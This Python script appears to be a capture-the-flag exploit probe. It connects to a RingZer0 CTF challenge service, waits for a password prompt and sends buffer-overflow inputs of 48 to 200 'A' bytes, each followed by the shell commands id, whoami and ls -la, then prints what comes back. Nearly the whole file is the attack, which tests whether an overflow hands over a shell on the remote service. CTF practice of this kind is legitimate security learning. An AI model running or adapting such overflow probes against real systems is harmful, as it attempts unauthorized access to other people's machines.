#!/usr/bin/env python3
import select
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10181

def drain(s, seconds=2.0):
    out = b""
    end = time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            continue
        data = s.recv(4096)
        if not data:
            return out, True
        out += data
    return out, False

def wait_prompt(s, seconds=4.0):
    out = b""
    end = time.time() + seconds
    while time.time() < end and b"Rao password:>" not in out:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            continue
        data = s.recv(4096)
        if not data:
            return out, True
        out += data
    return out, False

cases = [
    ("normal-correct-shape", b"test\nid\n"),
    ("overflow48-then-id", b"A"*48 + b"\nid\nwhoami\nls -la\n"),
    ("overflow64-then-id", b"A"*64 + b"\nid\nwhoami\nls -la\n"),
    ("overflow80-then-id", b"A"*80 + b"\nid\nwhoami\nls -la\n"),
    ("overflow200-then-id", b"A"*200 + b"\nid\nwhoami\nls -la\n"),
]

for name, payload in cases:
    print(f"=== {name} ===", flush=True)
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        before, closed = wait_prompt(s)
        print("before", repr(before), "closed", closed, flush=True)
        s.sendall(payload)
        out, closed = drain(s, 4.0)
        print("after", repr(out), "closed", closed, flush=True)
